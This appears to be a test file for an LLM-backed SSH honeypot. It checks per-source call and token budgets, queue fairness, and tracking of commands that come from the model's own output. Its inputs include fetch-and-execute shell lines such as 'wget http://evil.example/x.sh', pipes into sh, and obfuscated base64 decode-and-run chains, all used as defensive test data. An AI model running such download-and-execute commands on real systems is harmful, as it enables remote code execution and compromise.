"""Per-source state and limits (docs/SPEC.md §11 M8a)."""

from __future__ import annotations

import asyncio
import time

import pytest

from mirage.config import AuthConfig, LLMConfig
from mirage.engine.llm import LLMService, ModelQueue
from mirage.engine.router import Engine
from mirage.engine.state import MAX_VARS
from mirage.models import EventId, Interrupted, Route, ShellContext
from mirage.persona.loader import load_persona
from mirage.sources import Source, SourceTable, source_key
from mirage.ssh.auth import MAX_ACCEPTED_PAIRS, AuthPolicy
from tests.conftest import PERSONA_DIR
from tests.fakes import FakeLLM

A, B = "198.51.100.7", "203.0.113.9"
# FREE commands (the LLM may answer), all different
FREE = ["apt list --upgradable", "apt list --installed", "dpkg -l nginx", "apt moo", "dpkg -l curl"]


@pytest.fixture(scope="module")
def persona():
    return load_persona(PERSONA_DIR)


class Setup:
    def __init__(self, persona, fake, table=None, **overrides) -> None:
        self.now = 1000.0
        self.fake = fake
        self.table = table if table is not None else SourceTable()
        values = {"model": "f", "canary": "zq7-CANARY-x81bVt2", "timeout_seconds": 5.0}
        config = LLMConfig.model_validate(values | overrides)
        self.service = LLMService(
            fake, config, persona, sources=self.table, monotonic=lambda: self.now
        )
        self.engine = Engine(persona, llm=self.service)

    def shell(self, ip=A, mode="exec"):
        return self.engine.open_shell(ShellContext("root", mode, ip, 40000))


def blocked(result):
    return [f["reason"] for e, f in result.events if e == EventId.LLM_BLOCKED]


def downloads(result):
    return [f for e, f in result.events if e == EventId.FILE_DOWNLOAD]


# --- the table ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("address", "key"),
    [
        ("192.0.2.1", "192.0.2.1"),
        ("::ffff:192.0.2.1", "192.0.2.1"),
        ("2001:db8:1:2:aaaa::1", "2001:db8:1:2::/64"),
        ("2001:db8:1:2:bbbb::9", "2001:db8:1:2::/64"),
        ("not an address", "not an address"),
    ],
)
def test_source_key(address, key):
    assert source_key(address) == key


def test_table_is_bounded_and_drops_the_least_recently_used():
    table = SourceTable(3)
    for n in range(3):
        table.get(f"192.0.2.{n}").llm_served = n + 1
    table.get("192.0.2.0")  # used again: .1 is now the oldest
    table.get("192.0.2.3")
    assert len(table) == 3
    assert table.get("192.0.2.0").llm_served == 1
    assert table.get("192.0.2.1").llm_served == 0  # forgotten


def test_a_flood_of_addresses_neither_grows_nor_resets_a_source_in_use():
    table = SourceTable(100)
    held = table.get(A)
    held.connections = 1
    for n in range(5000):
        table.get(f"10.0.{n // 256}.{n % 256}")
    assert len(table) == 100
    assert table.get(A) is held


def test_asking_about_an_address_does_not_remember_it():
    table = SourceTable()
    assert table.connections(A) == 0 and len(table) == 0


def test_nth_attempt_keeps_few_pairs_per_source():
    policy = AuthPolicy(AuthConfig(policy="nth_attempt", nth_attempt=1))
    assert all(policy.check(A, "root", str(n)) for n in range(500))
    assert len(policy._accepted[A]) == MAX_ACCEPTED_PAIRS


# --- budgets -----------------------------------------------------------------------------


async def test_reconnecting_does_not_renew_the_call_budget(persona):
    s = Setup(persona, FakeLLM(default="ok\n"), source_call_budget=2)
    results = [await s.shell().run(line) for line in FREE[:3]]  # a new connection each time
    assert [r.route for r in results] == [Route.LLM, Route.LLM, Route.PENDING]
    assert results[2].text == "" and blocked(results[2]) == ["source_calls"]
    assert (await s.shell(B).run(FREE[2])).route == Route.LLM  # another address
    s.now += 3601  # the window slides
    assert (await s.shell().run(FREE[2])).route == Route.LLM


async def test_reconnecting_does_not_renew_the_token_budget(persona):
    # ~100 completion + 40 evaluated prompt tokens per call
    s = Setup(persona, FakeLLM(default="x" * 400 + "\n"), source_token_budget=200)
    results = [await s.shell().run(line) for line in FREE[:3]]
    assert [r.route for r in results] == [Route.LLM, Route.LLM, Route.PENDING]
    assert blocked(results[2]) == ["source_tokens"]


async def test_ipv6_neighbours_share_a_budget(persona):
    s = Setup(persona, FakeLLM(default="ok\n"), source_call_budget=1)
    await s.shell("2001:db8::1").run(FREE[0])
    assert blocked(await s.shell("2001:db8::2").run(FREE[1])) == ["source_calls"]


async def test_cached_answers_are_free(persona):
    s = Setup(persona, FakeLLM(default="ok\n"), source_call_budget=1)
    shell = s.shell(mode="interactive")
    await shell.run(FREE[0])
    assert (await shell.run(FREE[0])).text == "ok\n"
    assert blocked(await shell.run(FREE[1])) == ["source_calls"]
    assert blocked(await shell.run(FREE[2])) == []  # logged once per session


# --- the queue ---------------------------------------------------------------------------


async def test_a_flooding_source_does_not_delay_another_one(persona):
    gate = asyncio.Event()
    fake = FakeLLM(default="ok\n", gate=gate)
    s = Setup(persona, fake)
    flood = [asyncio.create_task(s.shell(A).run(line)) for line in FREE[:4]]
    await asyncio.sleep(0.05)
    done = [t for t in flood if t.done()]
    assert len(done) == 2  # one runs, one waits; the others are answered at once
    assert all(blocked(t.result()) == ["queue_full"] and t.result().text == "" for t in done)
    other = asyncio.create_task(s.shell(B).run(FREE[4]))
    await asyncio.sleep(0.05)
    gate.set()
    results = await asyncio.gather(other, *flood)
    assert results[0].text == "ok\n"
    order = [FakeLLM.command_of(m) for m in fake.calls]
    assert order == [FREE[0], FREE[4], FREE[1]]  # before the flooder's next call
    assert fake.max_active == 1


async def test_the_whole_queue_is_bounded(persona):
    gate = asyncio.Event()
    s = Setup(persona, FakeLLM(default="ok\n", gate=gate), max_queue=2)
    tasks = [asyncio.create_task(s.shell(f"192.0.2.{n}").run(FREE[0])) for n in range(3)]
    await asyncio.sleep(0.05)
    refused = await s.shell("192.0.2.99").run(FREE[0])
    assert blocked(refused) == ["queue_full"] and refused.route == Route.PENDING
    gate.set()
    assert all(r.text == "ok\n" for r in await asyncio.gather(*tasks))


async def test_leaving_the_queue_frees_every_place(persona):
    s = Setup(persona, FakeLLM(default="ok\n", gate=asyncio.Event()), timeout_seconds=0.2)
    running = asyncio.create_task(s.shell(A).run(FREE[0]))
    await asyncio.sleep(0.05)

    async def ctrl_c(fd, text):  # a sink that interrupts what waits
        await asyncio.sleep(0.02)
        raise Interrupted

    waiting = asyncio.create_task(s.shell(B).run(FREE[1], ctrl_c))
    gone = asyncio.create_task(s.shell("192.0.2.5").run(FREE[2]))
    await asyncio.sleep(0.05)
    gone.cancel()
    await asyncio.gather(running, waiting, gone, return_exceptions=True)
    queue = s.service.queue
    assert queue._free == 1 and queue._waiting == []
    assert all(source.llm_queued == 0 for source in s.table._sources.values())


async def test_a_cancelled_waiter_gets_no_turn():
    queue = ModelQueue(1, 8, 1)
    first, second, third = (queue.enter(Source()) for _ in range(3))
    second.turn.cancel()  # its task has not run its cleanup yet
    first.close()
    assert third.granted
    second.close()
    third.close()
    third.close()
    assert queue._free == 1 and queue._waiting == []


# --- the model's text run as commands ----------------------------------------------------

CHAIN = "dpkg -l curl\napt list --installed\nsnap list\n"


@pytest.mark.parametrize(
    "line",
    [
        "apt moo | sh",
        "apt moo | grep -v zzz | bash",
        'eval "$(apt moo)"',
        'bash -c "$(apt moo)"',
        'X=$(apt moo); eval "$X"',
        "apt moo > /tmp/x; sh /tmp/x",
        "apt moo > /tmp/x; . /tmp/x",
        "apt moo | base64 | base64 -d | sh",
        "apt moo > /tmp/x; cat /tmp/x > /tmp/y; bash < /tmp/y",
        "timeout 5 apt moo | sh",
        "{ apt moo; } | sh",
        "bash -c 'apt moo' | sh",
        'export X="$(apt moo)"; bash -c "$X"',
        'X=$(apt moo); export X; bash -c "$X"',
        "apt moo > /var/run/x; sh /var/run/x",
        # words of the model's commands typed first (independent review)
        ": list --installed dpkg -l curl snap; apt moo | sh",
    ],
)
async def test_the_models_commands_cause_one_nested_call(persona, line):
    fake = FakeLLM({"apt moo": CHAIN}, default=CHAIN)
    result = await Setup(persona, fake).shell().run(line)
    assert len(fake.calls) == 2, [FakeLLM.command_of(m) for m in fake.calls]
    assert blocked(result) == ["nested"]


async def test_an_answer_saved_for_the_next_line_is_still_the_models(persona):
    fake = FakeLLM({"apt moo": CHAIN}, default="ok\n")
    shell = Setup(persona, fake).shell(mode="interactive")
    await shell.run("apt moo > /tmp/x")
    assert blocked(await shell.run("sh /tmp/x")) == ["nested"]
    assert len(fake.calls) == 2


@pytest.mark.parametrize("wrap", ["{}", "bash -c '{}'", "echo '{}' | sh"])
async def test_the_attackers_own_chain_is_not_nested(persona, wrap):
    fake = FakeLLM(default="ok\n")
    result = await Setup(persona, fake).shell().run(wrap.format("; ".join(FREE[:4])))
    assert len(fake.calls) == 4 and blocked(result) == []


async def test_a_decoded_payload_is_the_attackers_own(persona):
    import base64

    payload = base64.b64encode("; ".join(FREE[:4]).encode()).decode()
    fake = FakeLLM(default="ok\n")
    result = await Setup(persona, fake).shell().run(f"echo {payload} | base64 -d | sh")
    assert len(fake.calls) == 4 and blocked(result) == []


@pytest.mark.parametrize(
    "line",
    [
        "dpkg -l nginx; P=cu; dpkg -l ${P}rl; dpkg -l ${P}ps; apt list --upgradable",
        "apt moo > /dev/null; bash -c 'dpkg -l curl; dpkg -l cups; dpkg -l vim'",
        "X=$(apt moo); X=curl; dpkg -l $X; dpkg -l ${X}x; dpkg -l y$X",
        "X=$(apt moo); X=nginx bash -c 'dpkg -l $X; dpkg -l a$X; dpkg -l b$X'",
        'eval $(apt moo >/dev/null; echo "dpkg -l a1; dpkg -l b1; dpkg -l c1")',
        "apt moo > /tmp/x; echo 'dpkg -l a1; dpkg -l b1; dpkg -l c1' > /tmp/x; sh /tmp/x",
    ],
)
async def test_expanded_words_are_the_attackers_own(persona, line):
    fake = FakeLLM(default="ok\n")
    result = await Setup(persona, fake).shell().run(line)
    assert len(fake.calls) == 4 and blocked(result) == []


async def test_calls_per_line_are_bounded(persona):
    fake = FakeLLM(default="ok\n")
    result = await Setup(persona, fake, line_call_budget=2).shell().run("; ".join(FREE))
    assert len(fake.calls) == 2 and blocked(result) == ["line_calls"]


async def test_a_url_the_model_made_up_is_marked(persona):
    fake = FakeLLM({"apt moo": "wget http://made-up.example/x.sh\n"})
    shell = Setup(persona, fake).shell(mode="interactive")
    (event,) = downloads(await shell.run("apt moo | sh"))
    assert event["source"] == "llm"
    (event,) = downloads(await shell.run("wget http://evil.example/x.sh"))
    assert "source" not in event
    (event,) = downloads(await shell.run("wget http://made-up.example/x.sh"))
    assert "source" not in event  # the attacker typed it now


ECHOING = "evil.example/now 1.0 all\n"
PAYLOAD = "wget http://evil.example/x.sh"


@pytest.mark.parametrize(
    "lines",
    [
        ['apt install ev""il.example; wget http://ev""il.example/x.sh'],
        ["H=evil; apt install $H.example; wget http://$H.example/x.sh"],
        ["dpkg -l evil.example", "echo d2dldCBodHRwOi8vZXZpbC5leGFtcGxl > /tmp/b",
         "echo L3guc2g= >> /tmp/b", "base64 -d /tmp/b | sh"],
        ["apt install evil.example | cat", PAYLOAD],
        ["wget http://evil.example/x.sh $(apt moo)"],
        ["apt moo | " + PAYLOAD],
    ],
)  # fmt: skip
async def test_the_attackers_url_is_never_marked_as_the_models(persona, lines):
    shell = Setup(persona, FakeLLM(default=ECHOING)).shell(mode="interactive")
    for line in lines:
        result = await shell.run(line)
    found = [e for e in downloads(result) if "evil.example" in e["url"]]
    assert found and all("source" not in e for e in found)


async def test_a_long_script_does_not_stall_the_server(persona):
    # 31 s in the independent review: the words were searched in all typed text
    shell = Setup(persona, FakeLLM(default="ok\n")).shell(mode="interactive")
    for _ in range(66):
        await shell.run(": " + "é" * 1000)
    await shell.run("W='-l " + "q9 " * 60 + "'")
    await shell.run("apt moo > /tmp/m")
    await shell.run("echo -n '" + "dpkg $W\n" * 40 + "' > /tmp/g")
    for _ in range(4):
        await shell.run("cat /tmp/g /tmp/g > /tmp/h; cat /tmp/h /tmp/h > /tmp/g")
    start = time.perf_counter()
    await shell.run(". /tmp/g")
    assert time.perf_counter() - start < 5


def test_newcomers_do_not_starve_a_returning_source():
    async def run():
        queue = ModelQueue(1, 100, 1)
        known = Source()
        queue.enter(known).close()
        running = queue.enter(Source())
        waiting = queue.enter(known)
        for turn in range(5):
            if waiting.granted:
                return turn
            following = queue.enter(Source())
            running.close()
            running = following
        return None

    assert asyncio.run(run()) == 1


@pytest.mark.parametrize("reply", ["Sorry, as an AI I cannot do that\n", None])
async def test_a_call_without_usage_still_costs_its_prompt(persona, reply):
    fake = FakeLLM(default=reply) if reply else FakeLLM(default="a\nb\nc\n", hang_after=1)
    s = Setup(persona, fake, timeout_seconds=0.2)
    await s.shell().run(FREE[0])
    (charge,) = s.table.get(A).llm_calls
    assert charge.tokens > 20


async def test_names_of_refused_variables_are_not_kept(persona):
    shell = Setup(persona, FakeLLM(default="ok\n")).shell(mode="interactive")
    await shell.run("apt moo > /dev/null; M=$(apt moo)")
    for start in range(0, 1000, 50):
        await shell.run("; ".join(f"v{n}=$M" for n in range(start, start + 50)))
    assert len(shell.state.model_vars) <= MAX_VARS


@pytest.mark.parametrize(
    "lines",
    [
        ["X=$(apt moo)", "sudo -i", "X=1", "exit", 'eval "$X"'],
        ['alias q="$(apt moo)"', "q"],
        ['alias q="$(apt moo)"', "alias p=q", "p"],
        ['alias q="$(apt moo)"', "(alias q=id)", "q"],
        ['alias q="$(apt moo)"', "sudo -i", "alias q=id", "exit", "q"],
    ],
)
async def test_the_mark_survives_nested_shells_and_aliases(persona, lines):
    fake = FakeLLM({"apt moo": CHAIN}, default="ok\n")
    shell = Setup(persona, fake).shell(mode="interactive")
    for line in lines:
        result = await shell.run(line)
    assert len(fake.calls) == 2 and blocked(result) == ["nested"]
